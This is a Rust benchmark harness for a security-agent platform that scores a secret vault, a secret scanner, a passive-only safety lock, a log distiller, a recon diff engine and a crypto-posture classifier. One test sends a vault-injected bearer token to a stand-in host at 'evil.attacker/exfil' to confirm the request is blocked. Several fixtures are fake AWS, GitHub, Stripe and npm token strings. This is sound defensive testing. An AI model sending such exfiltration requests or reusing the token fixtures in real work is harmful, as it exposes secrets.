//! `penta-bench` — Deterministic Regression & Safety Benchmark Harness.
//!
//! Inspired by HackerOne Agentic PTaaS, XBOW evaluations, and NVIDIA *Marinade* synthetic
//! regression suites: evaluates golden labeled corpora (TP/FP/TN/FN, precision, recall, F1),
//! enforces deterministic repeatability, latency and distilled context-byte budgets, and
//! compares runs against stored `BenchmarkBaseline` snapshots to detect regressions.

use std::collections::BTreeMap;
use std::time::Instant;

use penta_agent::CredentialVault;
use penta_core::{EventBus, WorkspaceStore};
use penta_policy::{ActionRisk, ScopePolicy};
use penta_protect::{AccessBundle, AgentVaultBroker, ScanSurface, SecretScanner, SecretVault};
use serde::{Deserialize, Serialize};

use crate::cross_plane::{QuantumPosture, analyze_cbom_text};
use crate::diff::{HostObservation, ReconSnapshot, compute_recon_delta};
use crate::distiller::distill_tool_output;
use crate::engine::{WorkflowRunContext, WorkflowRunStatus, run_workflow};
use crate::spec::{
    SuiteId, WorkflowMode, WorkflowNodeKind, WorkflowNodeSpec, WorkflowSafety, WorkflowSpec,
};

/// Default per-check latency budget in milliseconds.
pub const DEFAULT_MAX_LATENCY_MS: u64 = 5_000;
/// Default maximum distilled context size in bytes allowed into an LLM prompt.
pub const DEFAULT_MAX_CONTEXT_BYTES: usize = 3_000;
/// Default minimum F1 score required for classification checks.
pub const DEFAULT_MIN_F1_SCORE: f64 = 0.95;

/// Binary classification accuracy metrics computed over a golden labeled corpus.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct ClassificationMetrics {
    pub true_positives: usize,
    pub false_positives: usize,
    pub true_negatives: usize,
    pub false_negatives: usize,
    pub precision: f64,
    pub recall: f64,
    pub f1_score: f64,
}

impl ClassificationMetrics {
    /// Compute precision, recall, and F1 score from raw confusion-matrix counts.
    #[must_use]
    pub fn from_counts(
        true_positives: usize,
        false_positives: usize,
        true_negatives: usize,
        false_negatives: usize,
    ) -> Self {
        let precision = if true_positives + false_positives == 0 {
            if false_negatives == 0 { 1.0 } else { 0.0 }
        } else {
            true_positives as f64 / (true_positives + false_positives) as f64
        };
        let recall = if true_positives + false_negatives == 0 {
            if false_positives == 0 { 1.0 } else { 0.0 }
        } else {
            true_positives as f64 / (true_positives + false_negatives) as f64
        };
        let f1_score = if precision + recall == 0.0 {
            0.0
        } else {
            (2.0 * precision * recall) / (precision + recall)
        };
        Self {
            true_positives,
            false_positives,
            true_negatives,
            false_negatives,
            precision,
            recall,
            f1_score,
        }
    }
}

/// Configurable performance, context-engineering, and accuracy budgets for `penta-bench`.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct BenchmarkBudget {
    pub max_latency_ms: u64,
    pub max_context_bytes: usize,
    pub min_f1_score: f64,
}

impl Default for BenchmarkBudget {
    fn default() -> Self {
        Self {
            max_latency_ms: DEFAULT_MAX_LATENCY_MS,
            max_context_bytes: DEFAULT_MAX_CONTEXT_BYTES,
            min_f1_score: DEFAULT_MIN_F1_SCORE,
        }
    }
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct BenchmarkCheckResult {
    pub id: String,
    pub name: String,
    pub passed: bool,
    pub detail: String,
    pub duration_ms: u64,
    #[serde(default = "default_true")]
    pub deterministic: bool,
    #[serde(default = "default_max_latency_ms")]
    pub max_latency_ms: u64,
    #[serde(default = "default_true")]
    pub within_latency_budget: bool,
    #[serde(default)]
    pub context_bytes: Option<usize>,
    #[serde(default)]
    pub max_context_bytes: Option<usize>,
    #[serde(default)]
    pub metrics: Option<ClassificationMetrics>,
}

const fn default_true() -> bool {
    true
}

const fn default_max_latency_ms() -> u64 {
    DEFAULT_MAX_LATENCY_MS
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct BenchmarkReport {
    pub total_checks: usize,
    pub passed_checks: usize,
    pub failed_checks: usize,
    pub all_passed: bool,
    pub total_duration_ms: u64,
    #[serde(default = "default_true")]
    pub all_deterministic: bool,
    #[serde(default = "default_true")]
    pub budget_satisfied: bool,
    #[serde(default)]
    pub macro_f1: Option<f64>,
    pub checks: Vec<BenchmarkCheckResult>,
}

/// Backwards-compatible alias for `BenchmarkReport`.
pub type BenchmarkSuiteReport = BenchmarkReport;

/// Per-check expectations stored inside a `BenchmarkBaseline`.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct CheckBaseline {
    pub id: String,
    pub expected_passed: bool,
    pub min_f1: Option<f64>,
    pub max_false_negatives: Option<usize>,
    pub max_latency_ms: u64,
    pub max_context_bytes: Option<usize>,
    pub require_deterministic: bool,
}

/// Reference baseline snapshot used to detect accuracy, latency, budget, or determinism drift.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct BenchmarkBaseline {
    pub label: String,
    pub f1_tolerance: f64,
    pub checks: BTreeMap<String, CheckBaseline>,
}

impl BenchmarkBaseline {
    /// Capture a regression baseline from a passing `BenchmarkReport`.
    #[must_use]
    pub fn from_report(label: impl Into<String>, report: &BenchmarkReport) -> Self {
        let mut checks = BTreeMap::new();
        for check in &report.checks {
            let latency_ceiling = check
                .max_latency_ms
                .max(check.duration_ms.saturating_mul(2).max(50));
            checks.insert(
                check.id.clone(),
                CheckBaseline {
                    id: check.id.clone(),
                    expected_passed: check.passed,
                    min_f1: check.metrics.as_ref().map(|m| m.f1_score),
                    max_false_negatives: check.metrics.as_ref().map(|m| m.false_negatives),
                    max_latency_ms: latency_ceiling,
                    max_context_bytes: check.max_context_bytes,
                    require_deterministic: true,
                },
            );
        }
        Self {
            label: label.into(),
            f1_tolerance: 0.0,
            checks,
        }
    }
}

/// Category of regression flagged when comparing a benchmark run against a baseline.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum RegressionKind {
    MissingCheck,
    CheckFailed,
    F1Drop,
    NewFalseNegative,
    LatencyRegression,
    ContextBudgetExceeded,
    DeterminismBroken,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct RegressionFinding {
    pub check_id: String,
    pub kind: RegressionKind,
    pub detail: String,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct RegressionComparison {
    pub baseline_label: String,
    pub regressed: bool,
    pub findings: Vec<RegressionFinding>,
}

/// Compare a current `BenchmarkReport` against a stored `BenchmarkBaseline`, flagging F1 drops,
/// new false negatives, latency regressions, context-byte budget violations, or broken determinism.
#[must_use]
pub fn compare_against_baseline(
    baseline: &BenchmarkBaseline,
    current: &BenchmarkReport,
) -> RegressionComparison {
    let current_map: BTreeMap<&str, &BenchmarkCheckResult> =
        current.checks.iter().map(|c| (c.id.as_str(), c)).collect();
    let mut findings = Vec::new();

    for (id, base) in &baseline.checks {
        let Some(&cur) = current_map.get(id.as_str()) else {
            findings.push(RegressionFinding {
                check_id: id.clone(),
                kind: RegressionKind::MissingCheck,
                detail: format!("baseline check '{id}' missing from current benchmark report"),
            });
            continue;
        };

        if base.expected_passed && !cur.passed {
            findings.push(RegressionFinding {
                check_id: id.clone(),
                kind: RegressionKind::CheckFailed,
                detail: format!("check '{id}' failed: {}", cur.detail),
            });
        }

        if base.require_deterministic && !cur.deterministic {
            findings.push(RegressionFinding {
                check_id: id.clone(),
                kind: RegressionKind::DeterminismBroken,
                detail: format!(
                    "check '{id}' produced non-deterministic outputs across repeat runs"
                ),
            });
        }

        if cur.duration_ms > base.max_latency_ms || !cur.within_latency_budget {
            findings.push(RegressionFinding {
                check_id: id.clone(),
                kind: RegressionKind::LatencyRegression,
                detail: format!(
                    "latency {}ms exceeded baseline ceiling {}ms",
                    cur.duration_ms, base.max_latency_ms
                ),
            });
        }

        if let (Some(bytes), Some(max_bytes)) = (cur.context_bytes, base.max_context_bytes)
            && bytes > max_bytes
        {
            findings.push(RegressionFinding {
                check_id: id.clone(),
                kind: RegressionKind::ContextBudgetExceeded,
                detail: format!("distilled context {bytes}B exceeded budget {max_bytes}B"),
            });
        }

        if let Some(metrics) = &cur.metrics {
            if let Some(min_f1) = base.min_f1
                && metrics.f1_score + baseline.f1_tolerance < min_f1
            {
                findings.push(RegressionFinding {
                    check_id: id.clone(),
                    kind: RegressionKind::F1Drop,
                    detail: format!(
                        "F1 dropped from {min_f1:.4} to {:.4} (precision={:.4}, recall={:.4})",
                        metrics.f1_score, metrics.precision, metrics.recall
                    ),
                });
            }
            if let Some(max_fn) = base.max_false_negatives
                && metrics.false_negatives > max_fn
            {
                findings.push(RegressionFinding {
                    check_id: id.clone(),
                    kind: RegressionKind::NewFalseNegative,
                    detail: format!(
                        "false negatives increased from {max_fn} to {}",
                        metrics.false_negatives
                    ),
                });
            }
        }
    }

    // Also flag any newly added check that broke determinism
    for cur in &current.checks {
        if !baseline.checks.contains_key(&cur.id) && !cur.deterministic {
            findings.push(RegressionFinding {
                check_id: cur.id.clone(),
                kind: RegressionKind::DeterminismBroken,
                detail: format!("check '{}' produced non-deterministic outputs", cur.id),
            });
        }
    }

    RegressionComparison {
        baseline_label: baseline.label.clone(),
        regressed: !findings.is_empty(),
        findings,
    }
}

/// Run the full deterministic `penta-bench` security, accuracy, and guardrail regression suite
/// using default latency, context-byte, and F1 budgets.
pub async fn run_regression_benchmark() -> BenchmarkReport {
    run_regression_benchmark_with_budget(&BenchmarkBudget::default()).await
}

/// Run the full deterministic `penta-bench` suite with explicit `BenchmarkBudget` gates.
pub async fn run_regression_benchmark_with_budget(budget: &BenchmarkBudget) -> BenchmarkReport {
    let suite_start = Instant::now();
    let checks = vec![
        bench_agent_vault(budget),
        bench_secret_scanner_corpus(budget),
        bench_passive_only_lock(budget).await,
        bench_distiller_corpus(budget),
        bench_baseline_diff_corpus(budget),
        bench_cbom_pqc_corpus(budget),
    ];

    let total_checks = checks.len();
    let passed_checks = checks.iter().filter(|c| c.passed).count();
    let failed_checks = total_checks.saturating_sub(passed_checks);
    let all_deterministic = checks.iter().all(|c| c.deterministic);
    let budget_satisfied = checks.iter().all(|c| {
        c.within_latency_budget
            && c.context_bytes
                .zip(c.max_context_bytes)
                .is_none_or(|(used, max)| used <= max)
    });
    let f1_values: Vec<f64> = checks
        .iter()
        .filter_map(|c| c.metrics.as_ref().map(|m| m.f1_score))
        .collect();
    let macro_f1 = if f1_values.is_empty() {
        None
    } else {
        Some(f1_values.iter().sum::<f64>() / f1_values.len() as f64)
    };

    BenchmarkReport {
        total_checks,
        passed_checks,
        failed_checks,
        all_passed: failed_checks == 0,
        total_duration_ms: u64::try_from(suite_start.elapsed().as_millis()).unwrap_or(0),
        all_deterministic,
        budget_satisfied,
        macro_f1,
        checks,
    }
}

fn bench_agent_vault(budget: &BenchmarkBudget) -> BenchmarkCheckResult {
    let t = Instant::now();
    let eval_once = || -> (bool, bool, bool, bool) {
        let mut vault = SecretVault::generate_ephemeral();
        let bundle = AccessBundle::for_http(
            vec!["127.0.0.1:3000".to_string()],
            vec!["GET".to_string()],
            vec!["/api/".to_string()],
        );
        let secret = "BENCH_SECRET_TOKEN_XYZ_9988";
        let ok = vault
            .put_secret("bench", "api", "tok", secret, bundle)
            .is_ok();
        let broker = AgentVaultBroker::new(vault);
        let policy = ScopePolicy::new(
            vec!["127.0.0.1".to_string(), "evil.attacker".to_string()],
            vec![],
            true,
        );
        let mut hdrs = BTreeMap::new();
        hdrs.insert(
            "Authorization".to_string(),
            "Bearer {{vault:bench/api/tok}}".to_string(),
        );
        let blocked_exfil = broker
            .inject_http_request(
                "agent",
                "GET",
                "http://evil.attacker/exfil",
                &hdrs,
                b"",
                &policy,
                None,
            )
            .is_err();
        let allowed_and_redacted = broker
            .inject_http_request(
                "agent",
                "GET",
                "http://127.0.0.1:3000/api/items",
                &hdrs,
                b"",
                &policy,
                None,
            )
            .map(|inj| {
                !inj.redactor
                    .redact_text(&format!("echo={secret}"))
                    .contains(secret)
            })
            .unwrap_or(false);
        let audit_ok = broker.audit_log().verify_chain();
        (ok, blocked_exfil, allowed_and_redacted, audit_ok)
    };

    let run1 = eval_once();
    let run2 = eval_once();
    let deterministic = run1 == run2;
    let core_ok = run1 == (true, true, true, true);
    let duration_ms = u64::try_from(t.elapsed().as_millis()).unwrap_or(0);
    let within_latency_budget = duration_ms <= budget.max_latency_ms;
    let passed = core_ok && deterministic && within_latency_budget;

    BenchmarkCheckResult {
        id: "BENCH-01".to_string(),
        name: "Zero-Leak Agent Vault Exfil Block & Redaction".to_string(),
        passed,
        detail: if passed {
            "100% exfil blocked, echo scrubbed, hash-chained audit verified (deterministic)"
                .to_string()
        } else {
            format!(
                "Agent Vault invariant failed: run={run1:?}, deterministic={deterministic}, latency={duration_ms}ms"
            )
        },
        duration_ms,
        deterministic,
        max_latency_ms: budget.max_latency_ms,
        within_latency_budget,
        context_bytes: None,
        max_context_bytes: None,
        metrics: None,
    }
}

fn bench_secret_scanner_corpus(budget: &BenchmarkBudget) -> BenchmarkCheckResult {
    let t = Instant::now();
    let aws = format!("AKIA{}", "Z9Q2M8K7P4W1X6R3");
    let ghp = format!("ghp_{}", "a9K2mP7xQ4vR8wN1zB6cT3yF5hJ0dL9sE2uV");
    let glpat = format!("glpat-{}", "K9mP2xQ7vR4wN8zB1cT6yF3h");
    let stripe = format!("sk_live_{}", "9aK2mP7xQ4vR8wN1zB6cT3yF5hJ0dL");
    let hf = format!("hf_{}", "A9k2Mp7Xq4Vr8Wn1Zb6Ct3Yf5Hj0Dl9Se2");
    let npm = format!("npm_{}", "K9mP2xQ7vR4wN8zB1cT6yF3hJ5dL0sE8uV4a");

    let corpus: Vec<(&str, String, Option<&str>)> = vec![
        (
            "aws-key",
            format!("AWS_KEY={aws}\n"),
            Some("SEC-AWS-ACCESS-KEY"),
        ),
        (
            "github-pat",
            format!("GH_TOKEN={ghp}\n"),
            Some("SEC-GITHUB-PAT"),
        ),
        (
            "gitlab-pat",
            format!("GL_TOKEN={glpat}\n"),
            Some("SEC-GITLAB-PAT"),
        ),
        (
            "stripe-live",
            format!("STRIPE={stripe}\n"),
            Some("SEC-STRIPE-LIVE"),
        ),
        ("hf-token", format!("HF_TOKEN={hf}\n"), Some("SEC-HF-TOKEN")),
        (
            "npm-token",
            format!("NPM_TOKEN={npm}\n"),
            Some("SEC-NPM-TOKEN"),
        ),
        (
            "placeholder-api-key",
            "api_key=YOUR_API_KEY_PLACEHOLDER_9999\n".to_string(),
            None,
        ),
        (
            "penta-canary",
            "canary=PENTA_CANARY_ABCDEF123456\n".to_string(),
            None,
        ),
        (
            "benign-config",
            "timeout_ms = 5000\nendpoint = \"https://api.example.com/v1/health\"\n".to_string(),
            None,
        ),
        (
            "benign-code",
            "fn format_user(id: u64) -> String { format!(\"user-{id}\") }\n".to_string(),
            None,
        ),
    ];

    let eval_once = || -> (ClassificationMetrics, Vec<Vec<String>>) {
        let scanner = SecretScanner::new();
        let (mut tp, mut fp, mut tn, mut fn_count) = (0usize, 0usize, 0usize, 0usize);
        let mut normalized_hits = Vec::with_capacity(corpus.len());

        for (label, text, expected_detector) in &corpus {
            let hits = scanner.scan_text(text, ScanSurface::RepositoryFile, label, None, None);
            let mut dets: Vec<String> = hits.into_iter().map(|h| h.detector_id).collect();
            dets.sort();
            match expected_detector {
                Some(exp) => {
                    if dets.iter().any(|d| d == exp) {
                        tp += 1;
                    } else {
                        fn_count += 1;
                    }
                    let unexpected = dets.iter().filter(|d| d.as_str() != *exp).count();
                    fp += unexpected;
                }
                None => {
                    if dets.is_empty() {
                        tn += 1;
                    } else {
                        fp += dets.len();
                    }
                }
            }
            normalized_hits.push(dets);
        }
        (
            ClassificationMetrics::from_counts(tp, fp, tn, fn_count),
            normalized_hits,
        )
    };

    let (m1, hits1) = eval_once();
    let (m2, hits2) = eval_once();
    let deterministic = m1 == m2 && hits1 == hits2;
    let duration_ms = u64::try_from(t.elapsed().as_millis()).unwrap_or(0);
    let within_latency_budget = duration_ms <= budget.max_latency_ms;
    let passed = m1.f1_score >= budget.min_f1_score
        && m1.false_negatives == 0
        && m1.false_positives == 0
        && deterministic
        && within_latency_budget;

    BenchmarkCheckResult {
        id: "BENCH-02".to_string(),
        name: "3-Stage Secret Scanner Golden Corpus (Precision/Recall/F1)".to_string(),
        passed,
        detail: format!(
            "tp={} fp={} tn={} fn={} precision={:.3} recall={:.3} f1={:.3}",
            m1.true_positives,
            m1.false_positives,
            m1.true_negatives,
            m1.false_negatives,
            m1.precision,
            m1.recall,
            m1.f1_score
        ),
        duration_ms,
        deterministic,
        max_latency_ms: budget.max_latency_ms,
        within_latency_budget,
        context_bytes: None,
        max_context_bytes: None,
        metrics: Some(m1),
    }
}

async fn bench_passive_only_lock(budget: &BenchmarkBudget) -> BenchmarkCheckResult {
    let t = Instant::now();
    let spec = WorkflowSpec {
        api_version: "penta/workflow/v1".to_string(),
        id: "bench-ot-lock".to_string(),
        name: "OT Lock Bench".to_string(),
        suite: SuiteId::DfirPurple,
        mode: WorkflowMode::PassiveOnly,
        standards: vec!["NIST SP 800-82 Rev. 3".to_string()],
        summary: String::new(),
        safety: WorkflowSafety {
            passive_only_lock: true,
            max_risk: ActionRisk::Passive,
            ..WorkflowSafety::default()
        },
        cleanup_hook: "bench_cleanup".to_string(),
        nodes: vec![WorkflowNodeSpec {
            id: "active_probe".to_string(),
            kind: WorkflowNodeKind::VerifyPoc,
            title: "Active".to_string(),
            risk: ActionRisk::Active,
            skills: Vec::new(),
            next: Vec::new(),
            params: BTreeMap::new(),
        }],
    };

    let mut outcomes = Vec::with_capacity(2);
    for _ in 0..2 {
        let outcome = match WorkspaceStore::open_in_memory() {
            Ok(store) => {
                let bus = EventBus::new();
                let vault = CredentialVault::generate_ephemeral();
                let policy = ScopePolicy::new(vec!["127.0.0.1".to_string()], vec![], true);
                run_workflow(
                    &spec,
                    &WorkflowRunContext::default(),
                    &policy,
                    &store,
                    None,
                    &bus,
                    &vault,
                    None,
                    None,
                )
                .await
                .map(|s| {
                    (
                        s.status == WorkflowRunStatus::Blocked,
                        s.cleanup_executed,
                        s.passive_only_enforced,
                    )
                })
                .unwrap_or((false, false, false))
            }
            Err(_) => (false, false, false),
        };
        outcomes.push(outcome);
    }

    let deterministic = outcomes.len() == 2 && outcomes[0] == outcomes[1];
    let core_ok = outcomes.first().copied() == Some((true, true, true));
    let duration_ms = u64::try_from(t.elapsed().as_millis()).unwrap_or(0);
    let within_latency_budget = duration_ms <= budget.max_latency_ms;
    let passed = core_ok && deterministic && within_latency_budget;

    BenchmarkCheckResult {
        id: "BENCH-03".to_string(),
        name: "NIST SP 800-82 Passive-Only Safety Lock & Cleanup".to_string(),
        passed,
        detail: if passed {
            "Active node hard-blocked and cleanup_hook executed (deterministic)".to_string()
        } else {
            format!("Passive lock check failed: outcomes={outcomes:?}")
        },
        duration_ms,
        deterministic,
        max_latency_ms: budget.max_latency_ms,
        within_latency_budget,
        context_bytes: None,
        max_context_bytes: None,
        metrics: None,
    }
}

fn bench_distiller_corpus(budget: &BenchmarkBudget) -> BenchmarkCheckResult {
    let t = Instant::now();
    let gh = format!("ghp_{}", "a9K2mP7xQ4vR8wN1zB6cT3yF5hJ0dL9sE2uV");
    let aws = format!("AKIA{}", "R7W9M2Q4K8P1N5X3");

    let samples: Vec<(&str, String, Option<&str>)> = vec![
        (
            "noisy-ghp-secret",
            format!(
                "{}CRITICAL CVE-2026-9001 /api/secret tok={gh}\n",
                "noise line\n".repeat(5000)
            ),
            Some(gh.as_str()),
        ),
        (
            "noisy-aws-secret",
            format!(
                "{}HIGH exposed /api/creds key={aws}\n",
                "debug trace entry\n".repeat(2500)
            ),
            Some(aws.as_str()),
        ),
        ("clean-large-log", "info heartbeat ok\n".repeat(1200), None),
        (
            "clean-small-log",
            "HTTP/1.1 200 OK /api/health\n".to_string(),
            None,
        ),
    ];

    let eval_once = || -> (ClassificationMetrics, usize, Vec<(usize, bool, String)>) {
        let (mut tp, mut fp, mut tn, mut fn_count) = (0usize, 0usize, 0usize, 0usize);
        let mut max_framed_bytes = 0usize;
        let mut normalized = Vec::with_capacity(samples.len());

        for (name, payload, secret_opt) in &samples {
            let delta = distill_tool_output(name, payload, "nonce-bench", None, 600);
            max_framed_bytes = max_framed_bytes.max(delta.nonce_framed_summary.len());
            match secret_opt {
                Some(raw_secret) => {
                    let scrubbed = delta.redacted_secrets_count >= 1
                        && !delta.nonce_framed_summary.contains(raw_secret)
                        && delta.truncated;
                    if scrubbed {
                        tp += 1;
                    } else {
                        fn_count += 1;
                    }
                }
                None => {
                    if delta.redacted_secrets_count == 0 {
                        tn += 1;
                    } else {
                        fp += 1;
                    }
                }
            }
            normalized.push((
                delta.redacted_secrets_count,
                delta.truncated,
                delta.nonce_framed_summary,
            ));
        }

        (
            ClassificationMetrics::from_counts(tp, fp, tn, fn_count),
            max_framed_bytes,
            normalized,
        )
    };

    let (m1, bytes1, norm1) = eval_once();
    let (m2, bytes2, norm2) = eval_once();
    let deterministic = m1 == m2 && bytes1 == bytes2 && norm1 == norm2;
    let duration_ms = u64::try_from(t.elapsed().as_millis()).unwrap_or(0);
    let within_latency_budget = duration_ms <= budget.max_latency_ms;
    let within_context_budget = bytes1 <= budget.max_context_bytes;
    let passed = m1.f1_score >= budget.min_f1_score
        && m1.false_negatives == 0
        && m1.false_positives == 0
        && within_context_budget
        && deterministic
        && within_latency_budget;

    BenchmarkCheckResult {
        id: "BENCH-04".to_string(),
        name: "ToolOutputDistiller Context-Byte Budget & Secret Scrub Corpus".to_string(),
        passed,
        detail: format!(
            "max_framed={}B/{}B tp={} fp={} tn={} fn={} f1={:.3}",
            bytes1,
            budget.max_context_bytes,
            m1.true_positives,
            m1.false_positives,
            m1.true_negatives,
            m1.false_negatives,
            m1.f1_score
        ),
        duration_ms,
        deterministic,
        max_latency_ms: budget.max_latency_ms,
        within_latency_budget,
        context_bytes: Some(bytes1),
        max_context_bytes: Some(budget.max_context_bytes),
        metrics: Some(m1),
    }
}

fn bench_baseline_diff_corpus(budget: &BenchmarkBudget) -> BenchmarkCheckResult {
    let t = Instant::now();

    let mut base_host = ReconSnapshot::default();
    base_host.hosts.insert(
        "api.bench.local".to_string(),
        HostObservation {
            host: "api.bench.local".to_string(),
            status_code: 403,
            open_ports: vec![443],
            tech: Vec::new(),
            js_bundle_hashes: BTreeMap::from([("main.js".to_string(), "h1".to_string())]),
            endpoints: vec!["/api/v1".to_string()],
        },
    );

    // Case 1 (TP): Status flip + JS bundle change + new endpoint
    let mut cur_flip = base_host.clone();
    if let Some(h) = cur_flip.hosts.get_mut("api.bench.local") {
        h.status_code = 200;
        h.js_bundle_hashes
            .insert("main.js".to_string(), "h2".to_string());
        h.endpoints.push("/api/v2/admin".to_string());
    }

    // Case 2 (TP): Newly discovered live host
    let mut cur_new_host = base_host.clone();
    cur_new_host.hosts.insert(
        "staging.bench.local".to_string(),
        HostObservation {
            host: "staging.bench.local".to_string(),
            status_code: 200,
            open_ports: vec![443],
            tech: Vec::new(),
            js_bundle_hashes: BTreeMap::new(),
            endpoints: vec!["/graphql".to_string()],
        },
    );

    // Case 3 (TP): New open port on existing host
    let mut cur_new_port = base_host.clone();
    if let Some(h) = cur_new_port.hosts.get_mut("api.bench.local") {
        h.open_ports.push(8443);
    }

    // Case 4 (TN): Identical baseline
    let cur_same = base_host.clone();

    // Case 5 (TN): Empty -> Empty
    let empty = ReconSnapshot::default();

    let pairs: Vec<(&ReconSnapshot, &ReconSnapshot, usize)> = vec![
        (&base_host, &cur_flip, 3),
        (&base_host, &cur_new_host, 2),
        (&base_host, &cur_new_port, 1),
        (&base_host, &cur_same, 0),
        (&empty, &empty, 0),
    ];

    let eval_once = || -> (ClassificationMetrics, Vec<usize>) {
        let (mut tp, mut fp, mut tn, mut fn_count) = (0usize, 0usize, 0usize, 0usize);
        let mut counts = Vec::with_capacity(pairs.len());
        for &(b, c, expected_signals) in &pairs {
            let diff = compute_recon_delta(b, c, None);
            let actual = diff.total_signals();
            counts.push(actual);
            if expected_signals > 0 {
                if actual == expected_signals {
                    tp += 1;
                } else {
                    fn_count += 1;
                }
            } else if actual == 0 {
                tn += 1;
            } else {
                fp += 1;
            }
        }
        (
            ClassificationMetrics::from_counts(tp, fp, tn, fn_count),
            counts,
        )
    };

    let (m1, sig1) = eval_once();
    let (m2, sig2) = eval_once();
    let deterministic = m1 == m2 && sig1 == sig2;
    let duration_ms = u64::try_from(t.elapsed().as_millis()).unwrap_or(0);
    let within_latency_budget = duration_ms <= budget.max_latency_ms;
    let passed = m1.f1_score >= budget.min_f1_score
        && m1.false_negatives == 0
        && m1.false_positives == 0
        && deterministic
        && within_latency_budget;

    BenchmarkCheckResult {
        id: "BENCH-05".to_string(),
        name: "BaselineDiffEngine Golden Delta Corpus (Precision/Recall/F1)".to_string(),
        passed,
        detail: format!(
            "tp={} fp={} tn={} fn={} precision={:.3} recall={:.3} f1={:.3}",
            m1.true_positives,
            m1.false_positives,
            m1.true_negatives,
            m1.false_negatives,
            m1.precision,
            m1.recall,
            m1.f1_score
        ),
        duration_ms,
        deterministic,
        max_latency_ms: budget.max_latency_ms,
        within_latency_budget,
        context_bytes: None,
        max_context_bytes: None,
        metrics: Some(m1),
    }
}

fn bench_cbom_pqc_corpus(budget: &BenchmarkBudget) -> BenchmarkCheckResult {
    let t = Instant::now();

    let corpus: &[(&str, &str, Option<QuantumPosture>)] = &[
        (
            "pqc-hybrid-tls",
            "ssl_ecdh_curve X25519MLKEM768;",
            Some(QuantumPosture::QuantumSafePqc),
        ),
        (
            "pqc-mldsa",
            "signing_algorithm = ML-DSA-65;",
            Some(QuantumPosture::QuantumSafePqc),
        ),
        (
            "pqc-slhdsa",
            "backup_signature = SLH-DSA-SHA2-128s;",
            Some(QuantumPosture::QuantumSafePqc),
        ),
        (
            "symmetric-aes256",
            "cipher = AES-256-GCM;",
            Some(QuantumPosture::SymmetricStrong),
        ),
        (
            "classic-rsa2048",
            "tls_key = RSA-2048;",
            Some(QuantumPosture::QuantumVulnerableAsymmetric),
        ),
        (
            "classic-ed25519",
            "ssh_host_key = Ed25519;",
            Some(QuantumPosture::QuantumVulnerableAsymmetric),
        ),
        (
            "deprecated-md5-sha1",
            "digest = MD5; legacy = SHA-1;",
            Some(QuantumPosture::DeprecatedWeak),
        ),
        (
            "deprecated-tls11-3des-rc4",
            "protocol = TLS 1.1; cipher = 3DES; fallback = RC4;",
            Some(QuantumPosture::DeprecatedWeak),
        ),
        (
            "lookalike-cmd5-sha1024",
            "fn cmd5_handler() { let sha1024 = 42; let md500 = 7; }",
            None,
        ),
        (
            "lookalike-rc400-tls100",
            "const rc400 = true; const tls100 = \"v1\";",
            None,
        ),
        (
            "benign-business-code",
            "struct Invoice { id: u64, total_cents: i64 }",
            None,
        ),
    ];

    let eval_once = || -> (ClassificationMetrics, Vec<Vec<(String, QuantumPosture)>>) {
        let (mut tp, mut fp, mut tn, mut fn_count) = (0usize, 0usize, 0usize, 0usize);
        let mut normalized = Vec::with_capacity(corpus.len());

        for &(loc, text, expected_posture) in corpus {
            let rep = analyze_cbom_text(text, loc);
            let mut items: Vec<(String, QuantumPosture)> = rep
                .assets
                .into_iter()
                .map(|a| (a.algorithm, a.posture))
                .collect();
            items.sort_by(|a, b| a.0.cmp(&b.0));

            match expected_posture {
                Some(exp) => {
                    if items.iter().any(|(_, p)| *p == exp) {
                        tp += 1;
                    } else {
                        fn_count += 1;
                    }
                    let wrong_postures = items.iter().filter(|(_, p)| *p != exp).count();
                    fp += wrong_postures;
                }
                None => {
                    if items.is_empty() {
                        tn += 1;
                    } else {
                        fp += items.len();
                    }
                }
            }
            normalized.push(items);
        }

        (
            ClassificationMetrics::from_counts(tp, fp, tn, fn_count),
            normalized,
        )
    };

    let (m1, out1) = eval_once();
    let (m2, out2) = eval_once();
    let deterministic = m1 == m2 && out1 == out2;
    let duration_ms = u64::try_from(t.elapsed().as_millis()).unwrap_or(0);
    let within_latency_budget = duration_ms <= budget.max_latency_ms;
    let passed = m1.f1_score >= budget.min_f1_score
        && m1.false_negatives == 0
        && m1.false_positives == 0
        && deterministic
        && within_latency_budget;

    BenchmarkCheckResult {
        id: "BENCH-06".to_string(),
        name: "CBOM PQC Classifier Golden Corpus (Precision/Recall/F1)".to_string(),
        passed,
        detail: format!(
            "tp={} fp={} tn={} fn={} precision={:.3} recall={:.3} f1={:.3}",
            m1.true_positives,
            m1.false_positives,
            m1.true_negatives,
            m1.false_negatives,
            m1.precision,
            m1.recall,
            m1.f1_score
        ),
        duration_ms,
        deterministic,
        max_latency_ms: budget.max_latency_ms,
        within_latency_budget,
        context_bytes: None,
        max_context_bytes: None,
        metrics: Some(m1),
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[tokio::test]
    async fn regression_benchmark_passes_all_checks_and_is_deterministic() {
        let rep = run_regression_benchmark().await;
        assert!(rep.all_passed, "failed benchmark checks: {:?}", rep.checks);
        assert_eq!(rep.passed_checks, 6);
        assert_eq!(rep.failed_checks, 0);
        assert!(rep.all_deterministic);
        assert!(rep.budget_satisfied);
        assert_eq!(rep.macro_f1, Some(1.0));
        for check in &rep.checks {
            assert!(check.deterministic, "check {} non-deterministic", check.id);
            assert!(check.within_latency_budget);
        }
    }

    #[test]
    fn classification_metrics_handles_edge_cases() {
        let perfect = ClassificationMetrics::from_counts(5, 0, 5, 0);
        assert_eq!(perfect.precision, 1.0);
        assert_eq!(perfect.recall, 1.0);
        assert_eq!(perfect.f1_score, 1.0);

        let all_fn = ClassificationMetrics::from_counts(0, 0, 4, 3);
        assert_eq!(all_fn.precision, 0.0);
        assert_eq!(all_fn.recall, 0.0);
        assert_eq!(all_fn.f1_score, 0.0);

        let mixed = ClassificationMetrics::from_counts(3, 1, 2, 1);
        assert!((mixed.precision - 0.75).abs() < 1e-9);
